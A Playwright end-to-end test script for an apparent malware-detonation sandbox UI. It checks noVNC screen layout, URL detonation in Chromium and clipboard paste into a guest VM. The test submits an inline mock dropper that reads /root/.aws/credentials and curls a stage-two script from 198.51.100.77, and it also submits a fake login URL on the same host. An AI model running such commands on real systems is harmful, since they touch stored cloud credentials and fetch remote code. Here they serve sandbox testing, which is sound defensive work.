#!/usr/bin/env node
/**
 * Wave 47 Live Verification: Cockpit Declutter & Working Screen (noVNC)
 * 1. Alpine binary detonation: defaults to Screen (noVNC), live detonation output
 *    rendered inside guest DISPLAY=:0 xterm, Fit <-> 1:1 native resize (1280x800),
 *    1-row Causality tabs + Forensics menu, 1-row VM toolbar, compact Canary strip,
 *    zero clipped buttons, zero duplicate top pulsing banners.
 * 2. Alpine GUI URL detonation: Chromium renders Synthetic HTTP Sink without xterm overlay.
 * 3. Ubuntu clean interactive VM: CLEAN 0/100, X11 Paste (Send & Enter) injects URL/symbols.
 */

const fs = require('fs');
const path = require('path');
const { chromium } = require('/home/kripy/.claude/skills/playwright-skill/node_modules/playwright');

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8047';
const SECRETS_FILE = process.env.MALVIM_SECRETS_FILE || '/tmp/wave47_secrets.env';
const ARTIFACTS_DIR =
  process.env.ARTIFACTS_DIR ||
  '/home/kripy/.gemini/antigravity/brain/e36d59a0-8b3c-428a-bc79-acbabd56891b';

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const assert = (cond, msg) => {
  if (!cond) throw new Error(`ASSERTION FAILED: ${msg}`);
};

function readSecrets() {
  assert(fs.existsSync(SECRETS_FILE), `Missing secrets file: ${SECRETS_FILE}`);
  const out = {};
  for (const line of fs.readFileSync(SECRETS_FILE, 'utf-8').split(/\r?\n/)) {
    if (!line || line.startsWith('#') || !line.includes('=')) continue;
    const i = line.indexOf('=');
    out[line.slice(0, i).trim()] = line.slice(i + 1).trim();
  }
  return out;
}

async function waitAgentReady(cookie, sid, timeoutMs = 90000) {
  const end = Date.now() + timeoutMs;
  while (Date.now() < end) {
    const r = await fetch(`${BASE_URL}/api/v1/sessions/${sid}/events/history`, {
      headers: { Cookie: cookie },
    });
    if (r.ok) {
      const data = await r.json();
      const events = Array.isArray(data) ? data : data.events || [];
      if (events.some((e) => e.action === 'ready' || (e.tags || []).includes('agent:ready'))) {
        return events;
      }
    }
    await sleep(600);
  }
  throw new Error(`agent:ready timeout on ${sid}`);
}

async function execGuest(cookie, sid, cmd) {
  const r = await fetch(`${BASE_URL}/api/v1/sessions/${sid}/exec`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Cookie: cookie },
    body: JSON.stringify({ command: cmd, timeout: 10 }),
  });
  return r.json();
}

async function measureLayout(page) {
  return page.evaluate(() => {
    const rect = (el) => {
      if (!el) return null;
      const r = el.getBoundingClientRect();
      return { x: Math.round(r.x), y: Math.round(r.y), w: Math.round(r.width), h: Math.round(r.height) };
    };
    const q = (sel) => document.querySelector(sel);
    const tabBarEl = q('.proc-tabs-left');
    const tabEls = tabBarEl ? Array.from(tabBarEl.querySelectorAll('.ptab')) : [];
    const tabTops = tabEls.map((b) => Math.round(b.getBoundingClientRect().top));
    const tabWrapped = tabTops.length > 0 && Math.max(...tabTops) - Math.min(...tabTops) > 10;
    const vmToolbarBtns = Array.from(document.querySelectorAll('.vm-guest-btn'));
    const vmToolbarTops = vmToolbarBtns.map((b) => Math.round(b.getBoundingClientRect().top));
    const vmToolbarWrapped = vmToolbarTops.length > 0 && Math.max(...vmToolbarTops) - Math.min(...vmToolbarTops) > 10;

    const canvas = q('canvas');
    let canvasStats = null;
    if (canvas) {
      let distinctColors = 0;
      let lightSamples = 0;
      try {
        const ctx = canvas.getContext('2d');
        if (ctx && canvas.width > 0 && canvas.height > 0) {
          const data = ctx.getImageData(0, 0, canvas.width, canvas.height).data;
          const cols = new Set();
          const stepX = Math.max(1, Math.floor(canvas.width / 80));
          const stepY = Math.max(1, Math.floor(canvas.height / 50));
          for (let y = 0; y < canvas.height; y += stepY) {
            for (let x = 0; x < canvas.width; x += stepX) {
              const idx = (y * canvas.width + x) * 4;
              const r = data[idx], g = data[idx + 1], b = data[idx + 2];
              cols.add(`${r >> 4},${g >> 4},${b >> 4}`);
              if (r > 20 || g > 25 || b > 40) lightSamples++;
            }
          }
          distinctColors = cols.size;
        }
      } catch {}
      const cr = canvas.getBoundingClientRect();
      canvasStats = {
        attrW: canvas.width,
        attrH: canvas.height,
        domW: Math.round(cr.width),
        domH: Math.round(cr.height),
        visible: cr.width > 0 && cr.height > 0,
        distinctColorBuckets: distinctColors,
        lightSamples,
      };
    }

    const screenTab = Array.from(document.querySelectorAll('button')).find((b) =>
      (b.textContent || '').trim() === 'Screen (noVNC)'
    );

    return {
      honeyVaultTopBanner: rect(q('#banner-honey-vault-alert')),
      honeyVaultInlineStrip: rect(q('#honey-vault-alert')),
      causalityTabRows: tabWrapped ? 2 : 1,
      vmToolbarRows: vmToolbarWrapped ? 2 : 1,
      procTreeViewportRect: rect(q('#proc-tree-list')),
      screenTabSelected: screenTab ? screenTab.getAttribute('aria-selected') : null,
      canvasStats,
      clippedElements: Array.from(document.querySelectorAll('button')).filter((el) => {
        const r = el.getBoundingClientRect();
        return r.width > 0 && el.scrollWidth > el.clientWidth + 4;
      }).map((el) => ({ id: el.id, text: (el.textContent || '').trim().slice(0, 30) })),
    };
  });
}

async function main() {
  const secrets = readSecrets();
  const adminKey = secrets.MALVIM_ADMIN_API_KEY;
  assert(adminKey, 'MALVIM_ADMIN_API_KEY missing');

  const browser = await chromium.launch({
    executablePath: '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-gpu'],
  });

  const consoleErrors = [];
  const pageErrors = [];
  const server5xx = [];
  const createdSessions = [];

  try {
    const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
    const page = await context.newPage();
    page.on('console', (m) => {
      if (m.type() === 'error') consoleErrors.push(m.text());
    });
    page.on('pageerror', (e) => pageErrors.push(e.message));
    page.on('response', (r) => {
      if (r.status() >= 500) server5xx.push(`${r.status()} ${r.url()}`);
    });

    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'networkidle' });
    if (!(await page.locator('#modal-auth-unlock').isVisible())) {
      await page.click('#btn-global-auth-status');
    }
    await page.fill('#input-auth-api-key', adminKey);
    await page.fill('#input-auth-user-id', 'wave47_admin');
    await page.click('#btn-auth-unlock-submit');
    await page.waitForFunction(
      () => (document.querySelector('#btn-global-auth-status')?.textContent || '').toLowerCase().includes('admin'),
      { timeout: 10000 }
    );
    consoleErrors.length = 0;
    pageErrors.length = 0;
    server5xx.length = 0;

    const accessCookie = (await context.cookies()).find((c) => c.name === 'openware_access_token');
    assert(accessCookie && accessCookie.value, 'HttpOnly cookie required');
    const cookieHeader = `openware_access_token=${accessCookie.value}`;

    // [1/3] Alpine Binary Detonation
    console.log('[1/3] Verifying Alpine binary detonation in decluttered Cockpit + Screen (noVNC)...');
    const sampleScript = `#!/bin/sh
echo "[mal] wave47 multi-stage telemetry"
uname -a
cat /root/.aws/credentials >/dev/null 2>&1 || true
curl -s http://198.51.100.77/stage2.sh >/dev/null 2>&1 || true
sleep 20 &
`;
    const form = new FormData();
    form.append('file', new Blob([sampleScript], { type: 'text/x-shellscript' }), 'w47_dropper.sh');
    form.append('os_profile', 'linux_alpine');
    form.append('timeout_sec', '120');
    const detRes = await fetch(`${BASE_URL}/api/v1/sessions/detonate`, {
      method: 'POST',
      headers: { Cookie: cookieHeader },
      body: form,
    });
    assert(detRes.ok, `Alpine detonate failed: ${detRes.status}`);
    const detJson = await detRes.json();
    const alpineSid = detJson.session_id || detJson.id;
    createdSessions.push(alpineSid);
    await waitAgentReady(cookieHeader, alpineSid);
    await sleep(4500);

    await page.goto(`${BASE_URL}/sandbox?session=${alpineSid}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#left-vertical-splitter', { timeout: 15000 });
    await sleep(4000);

    const fitMetrics = await measureLayout(page);
    assert(fitMetrics.screenTabSelected === 'true', 'Must default to Screen (noVNC)');
    assert(fitMetrics.canvasStats?.visible, 'Canvas must be visible');
    assert(fitMetrics.honeyVaultTopBanner === null, 'Top duplicate pulsing banner must not render');
    assert(fitMetrics.honeyVaultInlineStrip && fitMetrics.honeyVaultInlineStrip.h <= 46, 'Inline Canary strip must be compact <=46px');
    assert(fitMetrics.causalityTabRows === 1, 'Causality tabs must stay on 1 row');
    assert(fitMetrics.vmToolbarRows === 1, 'VM toolbar must stay on 1 row');
    assert(fitMetrics.procTreeViewportRect && fitMetrics.procTreeViewportRect.h >= 620, 'Process tree height must be >=620px');
    assert(fitMetrics.clippedElements.length === 0, `Clipped elements found: ${JSON.stringify(fitMetrics.clippedElements)}`);

    // Verify Forensics dropdown tab works cleanly
    await page.click('#btn-causality-forensics-menu');
    await page.click('#tab-causality-memory');
    await sleep(300);
    await page.click('#tab-causality-processes');
    await sleep(300);

    // Verify Fit -> 1:1 native resize expands canvas to 1280x800
    await page.click('.vm-guest-btn:has-text("Fit")');
    await sleep(500);
    const nativeMetrics = await measureLayout(page);
    assert(nativeMetrics.canvasStats?.domW === 1280 && nativeMetrics.canvasStats?.domH === 800, '1:1 must resize DOM canvas to 1280x800');
    await page.click('.vm-guest-btn:has-text("1:1")');
    await sleep(300);
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave47_cockpit_alpine_live.png') });

    // [2/3] Alpine GUI URL Detonation
    console.log('[2/3] Verifying Alpine URL detonation renders Chromium cleanly without xterm cover...');
    const urlForm = new FormData();
    urlForm.append('url', 'http://198.51.100.77/login.php');
    urlForm.append('os_profile', 'linux_alpine');
    urlForm.append('timeout_sec', '120');
    const urlRes = await fetch(`${BASE_URL}/api/v1/sessions/detonate_url`, {
      method: 'POST',
      headers: { Cookie: cookieHeader },
      body: urlForm,
    });
    assert(urlRes.ok, `detonate_url failed: ${urlRes.status}`);
    const urlJson = await urlRes.json();
    const urlSid = urlJson.session_id || urlJson.id;
    createdSessions.push(urlSid);
    await waitAgentReady(cookieHeader, urlSid);
    await sleep(6000);

    const urlGuest = await execGuest(cookieHeader, urlSid, 'ps aux | grep -E "chromium|Live Detonation" | grep -v grep');
    assert((urlGuest.stdout || '').includes('chromium'), 'Expected Chromium running on DISPLAY=:0');
    assert(!(urlGuest.stdout || '').includes('Live Detonation'), 'URL detonation must NOT cover Chromium with Live Detonation xterm');

    await page.goto(`${BASE_URL}/sandbox?session=${urlSid}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#left-vertical-splitter', { timeout: 15000 });
    await sleep(4000);
    const urlMetrics = await measureLayout(page);
    assert(urlMetrics.canvasStats?.distinctColorBuckets >= 25, `Expected rendered Chromium HTML colors, got ${JSON.stringify(urlMetrics.canvasStats)}`);
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave47_url_chromium_rendered.png') });

    // [3/3] Ubuntu Clean Interactive VM + Paste X11 Key Injection
    console.log('[3/3] Verifying Ubuntu clean interactive VM & Paste X11 injection...');
    const ubRes = await fetch(`${BASE_URL}/api/v1/sessions`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', Cookie: cookieHeader },
      body: JSON.stringify({ os_profile: 'linux_ubuntu', timeout_sec: 120, trace_mode: 'tracerless' }),
    });
    assert(ubRes.ok, `Ubuntu create failed: ${ubRes.status}`);
    const ubJson = await ubRes.json();
    const ubuntuSid = ubJson.session_id || ubJson.id;
    createdSessions.push(ubuntuSid);
    await waitAgentReady(cookieHeader, ubuntuSid, 90000);
    await sleep(4000);

    await page.goto(`${BASE_URL}/sandbox?session=${ubuntuSid}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#left-vertical-splitter', { timeout: 15000 });
    await sleep(4000);

    const canvasBox = await page.locator('canvas').first().boundingBox();
    assert(canvasBox && canvasBox.width > 100, 'Ubuntu canvas missing');
    await page.mouse.click(canvasBox.x + 180, canvasBox.y + 140);
    await sleep(300);
    await page.click('#btn-vnc-paste');
    await page.fill('#popover-vnc-paste textarea', 'echo "W47:http://a.b/x?q=1" >/tmp/p47.txt');
    await page.click('#btn-vnc-paste-run');
    await sleep(1500);

    const ubPaste = await execGuest(cookieHeader, ubuntuSid, 'cat /tmp/p47.txt 2>/dev/null || echo MISSING');
    assert((ubPaste.stdout || '').includes('W47:http://a.b/x?q=1'), `Ubuntu Paste failed: ${JSON.stringify(ubPaste)}`);
    await page.screenshot({ path: path.join(ARTIFACTS_DIR, 'wave47_ubuntu_clean_paste.png') });

    assert(consoleErrors.length === 0, `Console errors: ${JSON.stringify(consoleErrors)}`);
    assert(pageErrors.length === 0, `Page errors: ${JSON.stringify(pageErrors)}`);
    assert(server5xx.length === 0, `Server 5xx: ${JSON.stringify(server5xx)}`);

    console.log(JSON.stringify({ status: 'WAVE47_E2E_PASSED', alpineSid, urlSid, ubuntuSid, fitMetrics, urlCanvas: urlMetrics.canvasStats }));
  } finally {
    for (const sid of createdSessions) {
      await fetch(`${BASE_URL}/api/v1/sessions/${sid}/terminate`, {
        method: 'POST',
        headers: { 'X-API-Key': adminKey },
      }).catch(() => {});
    }
    await browser.close();
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
